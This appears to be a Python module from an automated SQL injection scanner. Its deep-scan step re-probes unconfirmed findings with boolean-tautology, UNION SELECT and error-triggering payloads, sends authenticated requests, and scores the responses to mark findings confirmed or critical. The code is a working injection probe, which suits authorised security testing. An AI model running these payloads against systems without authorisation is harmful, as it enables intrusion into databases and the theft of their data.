"""
Deep Scan Node
Retries unconfirmed findings with aggressive payloads.
"""

import logging
import time
import json
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

logger = logging.getLogger(__name__)
REQUEST_TIMEOUT = 15


def _req(url, cookies=None):
    headers = {}
    cs = "; ".join(f"{k}={v}" for k, v in (cookies or {}).items())
    if cs:
        headers["Cookie"] = cs
    start = time.time()
    try:
        r = requests.get(url, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
        return {"status": r.status_code, "length": len(r.text), "time": time.time()-start,
                "body": r.text[:3000], "success": True}
    except:
        return {"status": 0, "length": 0, "time": time.time()-start, "body": "", "success": False}


def _inject(url, param, payload):
    p = urlparse(url)
    params = parse_qs(p.query, keep_blank_values=True)
    params[param] = [payload]
    q = urlencode({k: v[0] for k, v in params.items()})
    return urlunparse(p._replace(query=q))


def _is_error_page(body):
    lower = body.lower()
    return any(s in lower for s in [
        "sqlite_error", "syntax error", "sql error", "mysql error",
        "<title>error", "internal server error", "sequelizedatabaseerror",
    ])


def _is_json(body):
    try:
        json.loads(body)
        return True
    except:
        return False


AGGRESSIVE_PAYLOADS = [
    ("test' OR '1'='1", "test' AND '1'='2"),
    ("test') OR ('1'='1", "test') AND ('1'='2"),
    ("test' OR 'x'='x", "test' AND 'x'='y"),
    ("' OR '' = '", "' AND 'a' = 'b"),
    ("1 OR 1=1", "1 AND 1=2"),
    ("-1 OR 1=1", "-1 AND 1=2"),
]

ERROR_PAYLOADS = [
    "test'", 'test"', "test`", "test\\",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "test'; SELECT CASE WHEN (1=1) THEN 1 ELSE 0 END--",
]


def deep_scan(state):
    findings = state.get("findings", [])
    cookies = state.get("cookies", {})
    auth_token = state.get("auth_token")
    if auth_token:
        cookies = {**cookies, "token": auth_token}

    needs_retry = [f for f in findings if f["status"] != "CONFIRMED"]
    if not needs_retry:
        logger.info("[DEEP_SCAN] All confirmed, skipping")
        return {"findings": findings, "current_step": "enrich"}

    logger.info(f"[DEEP_SCAN] Retrying {len(needs_retry)} unconfirmed findings")

    for finding in needs_retry:
        endpoint = finding["endpoint"]
        param = finding["parameter"]
        old_conf = finding["confidence"]
        bonus = 0
        deep_evidence = {"aggressive_boolean": [], "aggressive_error": []}

        baseline = _req(_inject(endpoint, param, "test"), cookies)
        if not baseline["success"]:
            continue

        baseline_is_json = _is_json(baseline["body"])

        # Aggressive boolean
        for tp, fp in AGGRESSIVE_PAYLOADS:
            tr = _req(_inject(endpoint, param, tp), cookies)
            fr = _req(_inject(endpoint, param, fp), cookies)
            if not tr["success"] or not fr["success"]:
                continue

            result = {"true": tp, "false": fp, "true_len": tr["length"], "false_len": fr["length"]}

            # One triggers error, other doesn't
            tr_err = _is_error_page(tr["body"])
            fr_err = _is_error_page(fr["body"])
            if tr_err != fr_err:
                bonus = max(bonus, 25)
                result["error_differential"] = True

            # Response type change
            if _is_json(tr["body"]) != _is_json(fr["body"]):
                bonus = max(bonus, 20)
                result["type_diff"] = True

            # Length difference
            if abs(tr["length"] - fr["length"]) > 50:
                bonus = max(bonus, 15)
                result["length_diff"] = abs(tr["length"] - fr["length"])

            deep_evidence["aggressive_boolean"].append(result)
            if bonus >= 20:
                break

        # Aggressive error
        for payload in ERROR_PAYLOADS:
            r = _req(_inject(endpoint, param, payload), cookies)
            if not r["success"]:
                continue

            result = {"payload": payload, "status": r["status"], "length": r["length"]}

            if _is_error_page(r["body"]) and not _is_error_page(baseline["body"]):
                bonus = max(bonus, 20)
                result["triggered_error"] = True
                result["snippet"] = r["body"][:200]

            if baseline_is_json and not _is_json(r["body"]):
                bonus = max(bonus, 15)
                result["type_changed"] = True

            deep_evidence["aggressive_error"].append(result)

        # Update
        new_conf = min(old_conf + bonus, 100)
        finding["confidence"] = new_conf
        finding["evidence"]["deep_scan"] = deep_evidence

        # Update breakdown
        if bonus > 0:
            finding.setdefault("confidence_breakdown", {})["deep_scan_bonus"] = bonus

        if new_conf >= 75:
            finding["status"] = "CONFIRMED"
            finding["risk"] = "Critical"
        elif new_conf >= 55:
            finding["status"] = "LIKELY"
            finding["risk"] = "High"

        logger.info(f"[DEEP_SCAN] '{param}': {old_conf}% -> {new_conf}% ({finding['status']})")

    return {"findings": findings, "current_step": "enrich"}
